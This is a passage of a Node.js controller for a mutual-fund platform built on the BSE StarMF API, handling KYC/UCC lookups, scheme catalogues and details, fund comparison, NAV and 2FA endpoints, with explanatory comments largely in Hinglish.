    let reqObj = req.body && Object.keys(req.body).length ? req.body : orderRequestData.listPaymentDetail;
    return this.handleTrxnRequest("listPaymentDetail", reqObj, res);
  };
  getPaymentDetail = async (req, res) => {
    let reqObj = req.body && Object.keys(req.body).length ? req.body : orderRequestData.getPaymentDetail;
    return this.handleTrxnRequest("getPaymentDetail", reqObj, res);
  };

  // // Payment Methods
  uploadMis = async (req, res) => {
    let reqObj = req.body && Object.keys(req.body).length ? req.body : paymentRequestData.uploadMis;
    this.handlePaymentRequest("paymentReport", reqObj, res);
  };
  getMisDetails = async (req, res) => {
    let reqObj = req.body && Object.keys(req.body).length ? req.body : paymentRequestData.getMisDetails;
    this.handlePaymentRequest("getPaymentMisDetails", reqObj, res);
  };

  // ponytail: holding mode ka source of truth BSE hai, hamari DB nahi. Demat UCC par
  // order bina depository_acct ke reject hota hai (msgid 1522) aur "P" bhejna bhi
  // not_allowed hai. UCC shayad hi badalta hai, is liye process-level cache — stale
  // lage to container restart kaafi hai, TTL ki zaroorat tab hai jab DP details badlein.
  // ponytail: 60s TTL — UCC verify hone par cache khud bhool jaye, warna "pending"
  // hamesha ke liye chipak jata hai aur theek hone ke baad bhi order rukta rehta hai.
  _uccCache = {};
  async lookupUcc(ucc) {
    if (!ucc) return null;
    const hit = this._uccCache[ucc];
    if (hit && Date.now() < hit.exp) return hit.data;
    let info = null;
    try {
      if (!this.accessToken) await this.loginFunc();
      const { data } = await axios.post(
        `${this.bseDemoUrl}/v2/get_ucc`,
        { data: { member_code: { member_id: this.memberCode }, investor: { client_code: ucc } } },
        { headers: { Authorization: `Bearer ${this.accessToken}` }, timeout: 15000 }
      );
      info = data?.data || null;
    } catch (error) {
      console.error("UCC lookup failed:", bseMessage(error));
    }
    this._uccCache[ucc] = { data: info, exp: Date.now() + 60000 };
    return info;
  }

  async lookupDepository(ucc) {
    const info = await this.lookupUcc(ucc);
    const acct = (info?.depository || []).find((d) => d?.dp_id && d?.client_id);
    if (!acct) return null;
    // ponytail: key `depository` hai (iske bagair "required" aata hai), lekin value
    // UCC wala "CDSL" nahi — usay BSE "invalid" kehta hai. StarMF single-letter code
    // leta hai: CDSL=C, NSDL=N. Aur koi depository hai nahi, is liye do-tarfa map bas.
    const code = String(acct.depository_code || "").toUpperCase();
    return { depository: code.startsWith("N") ? "N" : "C", dp_id: acct.dp_id, client_id: acct.client_id };
  }

  // ponytail: KYC ka verdict yahin se — Laravel is endpoint ko investor ke bearer ke saath
  // poochta hai aur dono kyc_status columns khud likhta hai; browser kabhi nahi. lookupUcc
  // ka 60s cache jaan-boojh kar reuse hai: fail ke baad ek minute tak wahi jawab dohrayega.
  kycBseStatus = async (req, res) => {
    // ponytail: ye explicit "abhi poocho" hai — 60s cache yahan galat hai, kyunki fail ke
    // baad ka null bhi cache hota hai aur "Check again" ek minute tak wahi purana jawab
    // dohrata rehta. Order path ka cache waise hi rehta hai.
    delete this._uccCache[req.ucc];
    const record = await this.lookupUcc(req.ucc);
    if (!record) {
      // lookupUcc null deta hai chahe BSE down ho ya UCC hai hi nahi — dono ko ek hi
      // sach mat batao, log/support isi message ko padhte hain.
      return res.status(502).json({ status: "error", message: "Could not read this UCC from the exchange" });
    }

    // Client code browser se aata hai, is liye maalik ka faisla BSE ke record se hota hai:
    // kisi aur ke APPROVED UCC par apna KYC verified karwana yahin rukta hai.
    const owner = uccPan(record);
    const mine = investorPan(req.investor);
    if (owner && mine && owner !== mine) {
      console.warn("[kyc] UCC PAN mismatch", { ucc: req.ucc, owner, investor: req.investor?.id });
      return res.status(403).json({ status: "error", message: "This UCC belongs to a different PAN" });
    }
    if (!owner || !mine) {
      // Fail-open, par chup-chaap nahi: agar BSE ne shape badli to ye line logs mein dikhegi.
      console.warn("[kyc] UCC ownership unverified", { ucc: req.ucc, bsePan: Boolean(owner), investorPan: Boolean(mine) });
    }

    const verdict = kycFromUcc(record, req.ucc, IS_BSE_DEMO);
    if (verdict.kyc_status === "unknown") {
      // Field rename yahin pakda jayega — warna investor hamesha "awaiting verification" dekhta hai.
      console.warn("[kyc] unmapped ucc_status from BSE", { ucc: req.ucc, ucc_status: record?.ucc_status });
    }
    if (verdict.auto_verified_on_demo) {
      // Loud on purpose: this is the only trace that a UAT UCC was passed through.
      console.warn("[kyc] UAT host — PENDING_VERIFICATION treated as verified", { ucc: req.ucc });
    }
    return res.json({ status: "success", data: verdict });
  };

  async lookupScheme(code) {
    if (!code) return null;
    const needle = String(code).trim().toUpperCase();
    // A scheme in the QA book answers from the book (only while MF_QA_UCC is set).
    const canned = qaScheme(needle);
    if (canned) return canned;
    // Dev only (MF_AMFI_FALLBACK=1, never set in production) and only while BSE has not
    // logged us in: the same AMFI rows the catalogue lists on a box BSE will not talk to, so
    // a fund picked from that list can be ordered against the QA book. They carry no BSE
    // flags or minimums — every gate still runs, with the admin's house floor as the minimum.
    if (AMFI_FALLBACK && !this.accessToken) {
      const amfi = ((await getAmfiNavs()).schemes || []).find(
        (r) => String(r.scheme_bse_code || "").toUpperCase() === needle || String(r.scheme_isin || "").toUpperCase() === needle
      );
      if (amfi) return amfi;
    }
    const reqObj = {
      data: { start: 0, length: 50, fields: ["ALL"], count_only: false, filter_param: {}, search: { value: needle } },
    };
    await this.loginFunc();
    const schemesRes = await this.masterDataService.getSchemeMasterList(this.accessToken, reqObj);
    const lists = schemesRes?.data?.lists || [];
    const codeOf = (r) => String(r?.scheme_bse_code || r?.bse_scheme_code || "").trim().toUpperCase();
    const isinOf = (r) => String(r?.scheme_isin || r?.isin || "").trim().toUpperCase();
    const matches = lists.filter((r) => codeOf(r) === needle || isinOf(r) === needle);
    const live = matches.find(isTransactable);
    if (live) return live;
    const dead = matches[0];
    if (!dead) return null;
    // ponytail: BSE purane code ka mara hua row bhi rakhta hai (011-DP, is_active false)
    // jab ke chalta hua row naye code par hota hai (FR011-DP). Wahi ISIN + wahi code
    // suffix = wahi scheme, wahi plan/option — DP kabhi DR nahi ban jayega.
    return (
      lists.find((r) => isTransactable(r) && isinOf(r) === isinOf(dead) && codeOf(r).endsWith(needle)) ||
      dead
    );
  }

  getSchemeMasterList = async (req, res) => {
    const q = parseListQuery(req.body || {});
    // QA 6.2 — read once, and key the cache on it: an Explore card and the fund page it
    // opens were quoting different minimums for the same fund.
    const limits = await getLimits();
    const cacheKey = listCacheKey(q, limits);
    const cached = getListCache(cacheKey);
    if (cached) return res.json(cached);

    try {
      // getCatalogue poore cached master par filter lagata hai aur page uske BAAD kaatta
      // hai — `total` filter ke baad ki ginti hai, is liye frontend ka page count sach
      // bolta hai. Yahan dobara query() nahi: wo page ko dobara filter kar ke total
      // aur rows ko alag kar deta tha.
      const { list: pageRows, total, priced, fetched, unpriced, fields, sample, warming, enrichment, facets, returnsPending } = await getCatalogue(this, q);

      // The page rows are a fresh ARRAY but THE SAME OBJECTS as the process-wide master
      // index (catalogue.js: `rows.slice(...)`), and applyFloor writes in place. Flooring
      // them directly would raise the index itself — permanently, and again on every later
      // read, so the number would climb each time the admin touched the setting. Shallow
      // copy is enough: mapScheme flattens the minimums onto the row as scalars, and the
      // only nested value (`txn`) is a set of booleans applyFloor never looks at.
      const lists = pageRows.map((row) => {
        const copy = { ...row };
        applyFloor(limits, copy);
        // Audit #2 — say which minimums are the platform's own rule, not BSE's; Audit #3 —
        // the same lock-in the fund page shows (an ELSS card no longer reads "no lock-in").
        copy.minSource = minSources(row, copy);
        copy.lockIn = effectiveLockIn(copy);
        return copy;
      });

      const lookedUp = q.search || q.isin || q.scheme_code || q.category || q.amc;
      if (!lists.length && !fetched && !lookedUp) {
        // stale-if-error: kal ka catalogue dikhana 502 se behtar hai.
        const stale = getListCache(cacheKey, true);
        if (stale) return res.json(stale);
        return res.status(502).json({ status: "error", message: "Scheme list unavailable from the exchange" });
      }
      const payload = {
        status: "success",
        data: {
          count: total,
          total,
          start: q.start,
          length: q.length,
          // Every scheme in `lists` is priced; `unpriced` are matured/wound-up
          // schemes dropped from the catalogue, surfaced here for observability.
          // `enrichment` is how far the risk/age/returns warm pass has got. The risk and
          // returns FILTERS can only match rows it has already reached, so a client that
          // wants to be honest about coverage has the numbers to say so.
          catalogue: { priced, fetched, unpriced, fields, sample, enrichment: enrichment || null },
          // True only while the master index is still building: `total` is then this page's
          // own row count, not the catalogue's. Dropping this flag was what let the
          // warm-up page look like an authoritative answer.
          warming: warming === true,
          // 10Y / custom-period returns still downloading from AMFI (~2 min): poll again.
          returnsPending: returnsPending === true,
          // Audit #11 — the Category → Sub-category filter's options, in the catalogue's words.
          facets: facets || [],
          lists,
        },
      };
      // A warm-up page must not be cached — 5 minutes normally, and up to 24h as
      // stale-if-error. Caching it would keep serving a 20-row "whole catalogue" long
      // after the real index had landed.
      if (!warming && !returnsPending) setListCache(cacheKey, payload);
      res.json(payload);
    } catch (error) {
      const stale = getListCache(cacheKey, true);
      if (stale) {
        console.warn("[mf] BSE list failed, serving stale:", error.message);
        return res.json(stale);
      }
      res.status(500).json({ error: "Internal Server Error", details: error.message });
    }
  };

  /**
   * Get Detailed info for a particular fund including Chart data and Advanced Ratios
   */
  getSchemeDetails = async (req, res) => {
    try {
      // `option` (Audit #1) — "idcw-payout" / "idcw-reinvestment" from an ISIN-only fund URL:
      // BSE files both options under one ISIN, so the ISIN alone can name either.
      const { isin, scheme_code, option } = req.body;
      if (!isin && !scheme_code) {
        return res.status(400).json({ status: "error", message: "isin or scheme_code is required" });
      }

      const searchBse = async (value) => {
        const reqObj = JSON.parse(JSON.stringify(schemeRequestData.getSchemeMasterList));
        reqObj.data.search = { value };
        try {
          return await this.masterDataService.getSchemeMasterList(this.accessToken, reqObj);
        } catch (error) {
          const isUnauthorized = error.response?.status === 401 ||
                                 error.message?.includes("401") ||
                                 (error.response?.data && typeof error.response.data === "string" && error.response.data.includes("401 Authorization Required"));
          if (!isUnauthorized) throw error;
          this.accessToken = null;
          await this.loginFunc();
          return this.masterDataService.getSchemeMasterList(this.accessToken, reqObj);
        }
      };

      const needles = [...new Set([isin, scheme_code].filter(Boolean))];
      // A QA book scheme (by its BSE code, MF_QA_UCC only) answers with the book's master row,
      // so the Redeem/Switch forms see the same rulebook its orders are judged on.
      let scheme = qaScheme(scheme_code);
      // Dev only — the recorded live catalogue answers before AMFI or BSE (null unless
      // MF_DEV_CATALOGUE_SNAPSHOT is set; see mf/devSnapshot.js).
      const snap = scheme ? null : snapshotScheme(isin, scheme_code, option);

      // This path queries BSE directly rather than through catalogue.js, so it needs the
      // same AMFI fallback — otherwise every card the AMFI-backed list rendered opens on
      // "Scheme not found".
      //
      // ponytail: checked FIRST when the flag is on. The flag means BSE is known
      // unreachable (dev box is not IP-whitelisted), and its 21s timeout would otherwise
      // be paid on every fund page before falling back. Flag off = untouched BSE-only path.
      if (!scheme && !snap && AMFI_FALLBACK) {
        const want = needles.map((v) => String(v).trim().toUpperCase());
        scheme = ((await getAmfiNavs()).schemes || []).find((row) =>
          want.includes(String(row.scheme_isin || "").toUpperCase()) ||
          want.includes(String(row.scheme_bse_code || "").toUpperCase())
        ) || null;
        if (scheme) console.warn("[mf] AMFI fallback — scheme-details:", scheme.scheme_name);
      }

      if (!scheme && !snap) {
        // Moved down from the top of the handler: logging in to BSE is only worth its
        // round trip if we are about to query BSE. An AMFI hit above needs no token, and
        // on an unreachable host that login is a 21s wait on every fund page.
        if (!this.accessToken) await this.loginFunc();
        for (const value of needles) {
          const schemesRes = await searchBse(value);
          scheme = pickScheme(schemesRes?.data?.lists || [], isin, scheme_code, option);
          if (scheme) break;
        }
      }

      if (!scheme && !snap) return res.status(404).json({ status: "error", message: "Scheme not found" });
      const mapped = snap ? snap.row : mapScheme(scheme);
      // The 500 / 5000 that used to be pinned on here were the "hardcoded placeholder
      // values" the ticket calls out: BSE's real minimums live inside lumpsum[]/systematic[]
      // and mapScheme now reads them. Null still means BSE did not say — the UI omits the
      // line rather than inventing a floor the exchange never set.
      const transactions = snap ? snap.transactions : schemeTransactions(scheme);

      // QA 6.2 — the admin's own Min Lumpsum / Min SIP, applied where the page READS the
      // number rather than only where the order path refuses it. Both objects are freshly
      // built above, so raising them in place affects nothing else.
      const own = { minLumpsum: mapped.minLumpsum, minSip: mapped.minSip, minAdditional: transactions.lumpsum?.minAdditional ?? null };
      const limits = await getLimits();
      applyFloor(limits, mapped, transactions);
      // Audit #2 — "Min. for 2nd investment onwards" is BSE's additional-purchase minimum
      // (it used to print the REDEMPTION minimum). The platform's lumpsum floor binds every
      // purchase, top-ups included (purchaseNewOrder's houseFloor), so it lifts this one too —
      // through applyFloor itself, so the rule lives in one place.
      const topUp = { minLumpsum: own.minAdditional };
      applyFloor(limits, topUp);
      mapped.minAdditional = topUp.minLumpsum ?? null;
      // ...and the page labels a minimum that only the platform set as the platform's.
      mapped.minSource = minSources(own, mapped);

      let mf = null;
      try {
        mf = await loadFundNav(isin || mapped.scheme_isin, mapped.name);
      } catch (e) {
        console.error("mfapi load failed", e.message);
      }

      const { navs } = await getNavs(this);
      const navKeys = [isin || mapped.scheme_isin, scheme_code || mapped.scheme_bse_code];
      const bseNav = navFor(navs, ...navKeys);
      const navDate = navDateFor(navs, ...navKeys);
      const currentNav = bseNav || mf?.currentNav || mapped.nav || null;
      const returns = mf?.returns || calcReturns(currentNav, {});
      const realSeries = mf?.chartData?.length ? mf.chartData : [];
      const chartData = realSeries.length ? realSeries : buildChartSeries(currentNav, returns);

      // Ticket 5 — the AMC's monthly portfolio disclosure, as uploaded through the admin
      // panel. Fail-open: no upload for this scheme means the holdings sections stay hidden,
      // exactly as before.
      const profile = fundProfile(await getHoldings(mapped.scheme_isin, mapped.scheme_bse_code || scheme_code, mapped.name));
      const ratios = ratiosFromSeries(mf?.series || []);
      // Category average + rank, read off the in-memory master index. No network: the peer
      // NAV fan-out this replaces is what used to time out at nginx, which is why both rows
      // had been reading "NA" on every fund.
      const { categoryAvg, rank, peers: categoryPeers, rankedOf, categoryLabel, topPeers } = categoryRanking(mapped);

      const series = mf?.series || [];
      // Both forms of every period (Absolute / CAGR toggle) and the rolling-return
      // distribution, all from the same real NAV series. Empty series => every value null,
      // never a fabricated one.
      const periodReturns = returnsBoth(series);
      const rolling = rollingReturns(series);

      // Alpha/Beta need a benchmark. The scheme's own (`scheme_benchmark`) is preferred, but
      // it is empty for every scheme on the host we are pointed at, which is why both tiles
      // were blank. Falling back to the index SEBI prescribes for the category gives a real
      // number for most equity schemes — and `benchmarkSource` tells the page which it was,
      // so a category benchmark is never shown as if the AMC had named it.
      // Unrecognised benchmark or an unreachable index still means no tiles, never invented ones.
      let risk = null;
      // Audit #5 — a fund with a NAV history but no Alpha/Beta says why, instead of two
      // tiles that silently vanish: no priceable index for its category (debt, hybrid, gold,
      // international…), or one that exists but could not be measured against today.
      let alphaBetaNa = null;
      // QA I64 — the benchmark's own trailing returns (annualised), from the same index series.
      let benchmarkReturns = null;
      let benchSeries = [];
      try {
        const pick = benchmarkFor(mapped);
        const bench = await benchmarkSeries(pick.name);
        if (bench) benchmarkReturns = { name: bench.label, ...returnsBoth(bench.series).cagr };
        benchSeries = bench?.series || [];
        const ab = bench ? alphaBeta(series, bench.series) : null;
        if (ab) {
          risk = {
            ...ab,
            benchmark: bench.label,
            benchmarkRaw: bench.raw,
            benchmarkIsPriceIndex: bench.isPriceIndex,
            benchmarkSource: pick.source,
          };
        } else if (series.length) {
          alphaBetaNa = !resolveBenchmark(pick.name)
            ? "no benchmark series"
            : bench
            ? "too little shared history with its benchmark"
            : "benchmark series unavailable";
        }
      } catch (e) {
        console.warn("[mf] alpha/beta unavailable:", e.message);
      }

      // Client 2026-12-06 — Sharpe and Alpha for the Peer Comparison rows (see peerRiskRatios).
      // Only the three peers' NAVs are fetched, not the category fan-out that used to time out
      // at nginx. A peer slower than 4s shows "—" this time; its fetch finishes into the 6h
      // mfapi cache, so the next view has it.
      const selfRisk = peerRiskRatios(series, benchSeries);
      const within = (p, ms) => Promise.race([p, new Promise((r) => setTimeout(() => r(null), ms))]);
      const peersWithRisk = await Promise.all(
        (topPeers || []).map(async (p) => {
          const nav = await within(loadFundNav(p.scheme_isin, p.name).catch(() => null), 4000);
          return { ...p, ...peerRiskRatios(nav?.series || [], benchSeries) };
        }),
      );

      // Manager, objective and the SEBI risk level — none of them exist in BSE's master.
      // Dev snapshot: the recorded row carries the live site's copy, used when the feed misses.
      const extra = (await getEnrichment(mapped.scheme_bse_code || scheme_code)) || snap?.row || {};

      return res.json({
        status: "success",
        data: {
          scheme_info: {
            ...mapped,
            isin: mapped.scheme_isin || isin,
            scheme_code: mapped.scheme_bse_code || scheme_code,
            current_nav: currentNav,
            nav_date: navDate,
            returns,
            advancedRatios: {
              ...ratios,
              // The index goes out with the numbers, never separately: Alpha and Beta only
              // mean something next to what they were measured against.
              ...(risk
                ? {
                    alpha: risk.alpha,
                    beta: risk.beta,
                    benchmark: risk.benchmark,
                    benchmarkSource: risk.benchmarkSource,
                    benchmarkIsPriceIndex: risk.benchmarkIsPriceIndex,
                  }
                : alphaBetaNa
                ? { alphaBetaNa }
                : {}),
            },
            holdings: profile.holdings,
            risk: mapped.risk || extra.risk || null,
            riskRank: extra.riskRank ?? null,
            fundManagers: extra.fundManagers || [],
            objective: extra.objective || null,
            factsheetUrl: extra.factsheetUrl || null,
            // Audit #5 — the only link the fund page may send an investor off-site with: the
            // scheme's SID / KIM / SAI page, when that is what the feed's link is.
            documentsUrl: documentsUrl(extra.factsheetUrl),
            fundRating: extra.fundRating ?? null,
            // Ticket 3 — fund size, in ₹ crore. The unit is normalised inside kuvera.js so
            // nothing downstream has to know what the feed sends.
            aum: extra.aum ?? null,
            aumUnit: extra.aumUnit ?? null,
            expense: mapped.expense || extra.expense || null,
            // BSE's own lock-in wins; its column is empty on this host, which is why an ELSS
            // (locked three years by law) was showing none at all. Kuvera's value is in years.
            // Audit #3 — one rule shared with the cards and Compare (scheme.effectiveLockIn).
            lockIn: effectiveLockIn(mapped, extra.lockInYears),
            // "Plan inception": for a scheme older than 2013 the direct plan genuinely
            // starts 2013-01-01, so this is the plan's birthday, not the fund's.
            inceptionDate: extra.inceptionDate || periodReturns.inceptionDate || null,
            ageYears: extra.ageYears ?? periodReturns.years ?? null,
            transactions,
          },
          returns,
          periodReturns,
          rollingReturns: rolling,
          riskMetrics: risk,
          transactions,
          chartData,
          synthetic: !realSeries.length,
          holdings: profile.holdings,
          assetSplit: profile.assetSplit,
          sectors: profile.sectors,
          // A portfolio is a point-in-time fact; the page says which month it is showing.
          holdingsAsOf: profile.holdingsAsOf,
          categoryAvg,
          rank,
          categoryPeers,
          // How many schemes each rank was actually drawn from — NOT the size of the category.
          // The enrichment cache is empty for the first hour after a container restart, so a
          // category of 162 can have six funds with a 3Y figure in it; printing "rank 1 of
          // 162" then would be a flattering lie that heals itself an hour later, which is the
          // worst kind. The page prints this denominator beside every rank.
          rankedOf,
          categoryLabel,
          topPeers: peersWithRisk,
          selfRisk,
          benchmarkReturns,
        }
      });

    } catch (error) {
      console.error("Get Scheme Details Error:", error);
      return res.status(500).json({ status: "error", message: error.message });
    }
  };

  /**
   * Fund comparison — several schemes on one overlapping chart.
   *
   * The whole difficulty is inception dates. Two funds launched nine years apart cannot be
   * drawn on one axis by plotting raw NAV: the y-axis is meaningless across funds (a ₹15
   * NAV is not "cheaper" than a ₹1,700 one), and the older fund's extra history makes it
   * look like the younger one collapsed to nothing.
   *
   * So: find the latest inception among the funds picked, that is the only window all of
   * them actually lived through, rebase every fund to 100 on that date, and say in the
   * response which date that was and which fund set it. A fund with no NAV history at all
   * comes back with `series: []` and an explicit reason instead of taking the comparison
   * down with it.
   */
  compareSchemes = async (req, res) => {
    const body = req.body || {};
    const raw = Array.isArray(body.schemes) ? body.schemes : Array.isArray(body.data?.schemes) ? body.data.schemes : [];
    // ponytail: each entry is a NAV-history download on a cold cache; five is already a
    // wide comparison and keeps the endpoint inside nginx's read timeout.
    const MAX = 5;
    const picks = raw
      .map((s) => ({
        isin: String(s?.isin || s?.scheme_isin || "").trim(),
        code: String(s?.scheme_code || s?.code || s?.scheme_bse_code || "").trim(),
      }))
      .filter((s) => s.isin || s.code)
      .slice(0, MAX);

    if (picks.length < 2) {
      return res.status(400).json({ status: "error", message: "Pick at least two schemes to compare" });
    }

    try {
      const loaded = await Promise.all(
        picks.map(async (p) => {
          let scheme = null;
          // Dev only — the recorded live catalogue, so a dev box skips BSE's 21s timeout.
          const snap = snapshotScheme(p.isin, p.code);
          try {
            if (!snap) scheme = await this.lookupScheme(p.code || p.isin);
          } catch (e) {
            console.warn("[mf] compare lookup failed:", p.code || p.isin, e.message);
          }
          const mapped = snap ? snap.row : scheme ? mapScheme(scheme) : null;
          const name = mapped?.name || p.code || p.isin;
          let series = [];
          try {
            const mf = await loadFundNav(p.isin || mapped?.scheme_isin, name);
            series = mf?.series || [];
          } catch (e) {
            console.warn("[mf] compare NAV failed:", name, e.message);
          }
          const extra = (await getEnrichment(mapped?.scheme_bse_code || p.code)) || snap?.row || {};
          return {
            name,
            scheme_isin: mapped?.scheme_isin || p.isin || null,
            scheme_bse_code: mapped?.scheme_bse_code || p.code || null,
            category: mapped?.category || null,
            subType: mapped?.subType || null,
            plan: mapped?.plan || null,
            nav: mapped?.nav ?? null,
            risk: mapped?.risk || extra.risk || null,
            expense: mapped?.expense || extra.expense || null,
            fundRating: extra.fundRating ?? null,
            inceptionDate: extra.inceptionDate || null,
            // Audit #10 — the table's Age column read a field this response never carried.
            ageYears: extra.ageYears ?? null,
            // Audit #3 — the same lock-in rule as the fund page (an ELSS shows its 3 years).
            lockIn: effectiveLockIn(mapped || {}, extra.lockInYears),
            txn: mapped?.txn || null,
            series,
          };
        })
      );

      const withHistory = loaded.filter((f) => f.series.length > 1);
      // Latest first-NAV across the picks = the only stretch every one of them existed for.
      const commonStart = withHistory.length ? Math.max(...withHistory.map((f) => f.series[0].timestamp)) : null;
      const limiting = commonStart ? withHistory.find((f) => f.series[0].timestamp === commonStart)?.name || null : null;

      const funds = loaded.map((f) => {
        if (!f.series.length) {
          return { ...f, series: [], rebased: [], returns: null, unavailable: "No NAV history published for this scheme" };
        }
        const window = commonStart ? f.series.filter((p) => p.timestamp >= commonStart) : f.series;
        const base = window[0]?.nav;
        const rebased = base > 0 ? window.map((p) => ({ timestamp: p.timestamp, value: parseFloat(((p.nav / base) * 100).toFixed(4)), nav: p.nav })) : [];
        const { series, ...rest } = f;
        const returns = returnsBoth(f.series);
        return {
          ...rest,
          // Audit #10 — the feed's age when it has one, else the NAV history's own span: the
          // same fallback the fund page uses, so the two never disagree on a fund's age.
          ageYears: rest.ageYears ?? returns.years ?? null,
          inceptionDate: rest.inceptionDate || returns.inceptionDate || null,
          points: window.length,
          rebased,
          // Trailing returns stay on the fund's own full history — that is what a fund card
          // means by "3Y". The rebased line is the like-for-like view; these two answer
          // different questions and the UI labels them separately.
          returns,
          windowReturn:
            base > 0 && window.length > 1
              ? parseFloat((((window[window.length - 1].nav - base) / base) * 100).toFixed(2))
              : null,
        };
      });

      return res.json({
        status: "success",
        data: {
          commonStart: commonStart ? new Date(commonStart * 1000).toISOString().slice(0, 10) : null,
          // Naming the fund that shortened the window is the difference between "the chart
          // starts in 2019" and "it starts in 2019 because THIS fund launched then".
          limitedBy: limiting,
          rebasedTo: 100,
          funds,
        },
      });
    } catch (error) {
      console.error("Compare schemes error:", error);
      return res.status(500).json({ status: "error", message: error.message });
    }
  };

  // NFT Service Method

  // ponytail: teeno handler req.body dekhte hi nahi — nftRequestData ka hardcoded
  // sample payload seedha BSE ko jata hai. Yaani endpoint request se wired nahi hai:
  // asli bank/nominee/contact change karne se pehle body -> reqObj mapping likhni
  // padegi. Route ...auth par hai, magar guard is gap ko bharta nahi.
  nftBankAccountChange = async (req, res) => {
    let reqObj = nftRequestData.nftBankAccountChange;
    return this.handleNFTRequest("nftBankAccountChange", reqObj, res);
  };
  nftNomineeChange = async (req, res) => {
    let reqObj = nftRequestData.nftNomineeChange;
    return this.handleNFTRequest("nftNomineeChange", reqObj, res);
  };
  nftContactChange = async (req, res) => {
    let reqObj = nftRequestData.nftContactChange;
    return this.handleNFTRequest("nftContactChange", reqObj, res);
  };

  // Fetch 2FA Link Service

  get2FAUccNom = async (req, res) => {
    return this.fetch2FAUcc("get2FAUccNom", "UCC_NOM", req, res);
  };

  get2FAUccElog = async (req, res) => {
    return this.fetch2FAUcc("get2FAUccElog", "UCC_ELOG", req, res);
  };

  async fetch2FAUcc(serviceMethod, event, req, res) {
    const ucc = req.ucc || investorUcc(req.investor);
    if (!ucc) return res.status(400).json({ status: "error", message: "UCC is required" });
    // ponytail: UCC na mile to PAN khali jata hai aur BSE cryptic 507 deta hai —
    // "No valid responses generated". Yahin rok do, wajah saaf rahegi.
    const info = await this.lookupUcc(ucc);
    if (!info) {
      return res.status(404).json({ status: "error", message: `UCC ${ucc} not found on the exchange` });
    }
    const reqObj = twoFaUccPayload(event, { ucc, info, memberCode: this.memberCode });
    return this.handleFetch2FALinkRequest(serviceMethod, reqObj, res);
  }

  get2FAVerifyMandateCancel = async (req, res) => {
    let reqObj = fetch2FALinkRequestData.get2FAVerifyMandateCancel;
    return this.handleFetch2FALinkRequest(
      "get2FAVerifyMandateCancel",
      reqObj,
      res
    );
  };

  get2FAVerifySxpReg = async (req, res) => {
    let reqObj = fetch2FALinkRequestData.get2FAVerifySxpReg;
    return this.handleFetch2FALinkRequest("get2FAVerifySxpReg", reqObj, res);
  };

  get2FAVerifyOrderCancel = async (req, res) => {
    let reqObj = fetch2FALinkRequestData.get2FAVerifyOrderCancel;
    return this.handleFetch2FALinkRequest(
      "get2FAVerifyOrderCancel",
      reqObj,
      res
    );
  };

  getExchPgService = async (req, res) => {
    // use sample requestData or override with req.body
    const reqObj = req.body && Object.keys(req.body).length ? req.body : paymentRequestData.getExchPgService;
    return this.handlePaymentRequest("getExchPgService", reqObj, res);
  };

  // Send Payment Info
  sendPaymentInfo = async (req, res) => {
    const reqObj = req.body && Object.keys(req.body).length ? req.body : paymentRequestData.sendPaymentInfo;
    return this.handlePaymentRequest("sendPaymentInfo", reqObj, res);
  };

  // Nav Services

  getNavMasterList = async (req, res) => {
    let reqObj = JSON.parse(JSON.stringify(navRequestData.getNavMasterList));
    let filterCode = null;

    if (req.body && Object.keys(req.body).length) {
      if (req.body.data) {
        reqObj = req.body;
      } else {
        const { start, length, nav_date, scheme_code, isin, scheme_isin, ...otherFilters } = req.body;

        filterCode = scheme_code || isin || scheme_isin;

        // Force fetch more records if filtering to ensure we find the fund
        if (filterCode) {
          reqObj.data.start = 0;
          reqObj.data.length = 20000;
          reqObj.data.search = { value: filterCode };
        } else {
          if (start !== undefined) reqObj.data.start = start;
          if (length !== undefined) reqObj.data.length = length;
        }

        if (nav_date) reqObj.data.filter_param.nav_date = nav_date;
        reqObj.data.filter_param = { ...reqObj.data.filter_param, ...otherFilters };
      }
    }

    try {
      if (!this.accessToken) await this.loginFunc();
      const response = await this.navService.getNavMasterList(this.accessToken, reqObj);

      if (filterCode && response?.data?.lists) {
        const searchCode = filterCode.toString().trim().toUpperCase();

        const filteredList = response.data.lists.filter(item => {
          const bseCode = (item.bse_scheme_code || "").toString().trim().toUpperCase();
          const rtaCode = (item.rta_scheme_code || "").toString().trim().toUpperCase();
          const isinCode = (item.isin || item.scheme_isin || "").toString().trim().toUpperCase();
          const schemeName = (item.scheme_name || "").toString().trim().toUpperCase();

          return bseCode === searchCode || rtaCode === searchCode || isinCode === searchCode || schemeName.includes(searchCode);
        });

        response.data.lists = filteredList;
        response.data.count = filteredList.length;
      }

      res.json(response);
    } catch (error) {
      res.status(500).json({ error: "Internal Server Error", details: error.message });
    }
  };

  getSchemeReturns = async (req, res) => {
    const { scheme_code, years = 3 } = req.body;

    if (!scheme_code) {
      return res.status(400).json({ error: "scheme_code is required" });
    }

    try {
      const today = new Date();
      const currentNavDate = this.formatBseDate(today);

      const currentNavResp = await this.fetchNavForScheme(scheme_code, currentNavDate);

      const oldDate = new Date();
      oldDate.setFullYear(today.getFullYear() - years);
      const oldNavDate = this.formatBseDate(oldDate);

      const oldNavResp = await this.fetchNavForScheme(scheme_code, oldNavDate);

      const currentNav = currentNavResp?.data?.[0]?.nav_value;
      const oldNav = oldNavResp?.data?.[0]?.nav_value;
      const schemeName = currentNavResp?.data?.[0]?.scheme_name;

      if (!currentNav || !oldNav) {
        return res.json({
          status: "partial_data",
          message: "NAV data not available for one of the dates. Historical NAV data might be limited.",
          details: {
            current_nav: currentNav || "N/A",
            old_nav: oldNav || "N/A",
            current_date: currentNavDate,
            old_date: oldNavDate
          }
        });
      }

      const absoluteReturn = ((currentNav - oldNav) / oldNav) * 100;
      const cagr = (Math.pow(currentNav / oldNav, 1 / years) - 1) * 100;

      res.json({
        status: "success",
        scheme_name: schemeName,
        scheme_code: scheme_code,
        calculation_period: `${years} Years`,
        current_nav: currentNav,
        old_nav: oldNav,
        current_date: currentNavDate,
        old_date: oldNavDate,
        absolute_return: absoluteReturn.toFixed(2) + "%",
        annualized_return_cagr: cagr.toFixed(2) + "%"
      });

    } catch (error) {
      res.status(500).json({ error: error.message });
    }
  };

  formatBseDate(date) {
    return date.toLocaleDateString('en-GB', { day: '2-digit', month: 'short', year: 'numeric' }).replace(/ /g, '-');
  }

  // Helper: Convert Date object to BSE format "DD-MMM-YYYY" e.g. "05-May-2025"
  formatDate(date) {
    return date.toLocaleDateString('en-GB', {
      day: '2-digit',
      month: 'short',
      year: 'numeric'
    }).replace(/ /g, '-');
  }

  async fetchNavsForDate(dateInput) {
    const callNavService = async (token, req) => {
      return await this.navService.getNavMasterList(token, req);
    };

    if (!this.accessToken) await this.loginFunc();

    // Accept both Date objects and formatted date strings
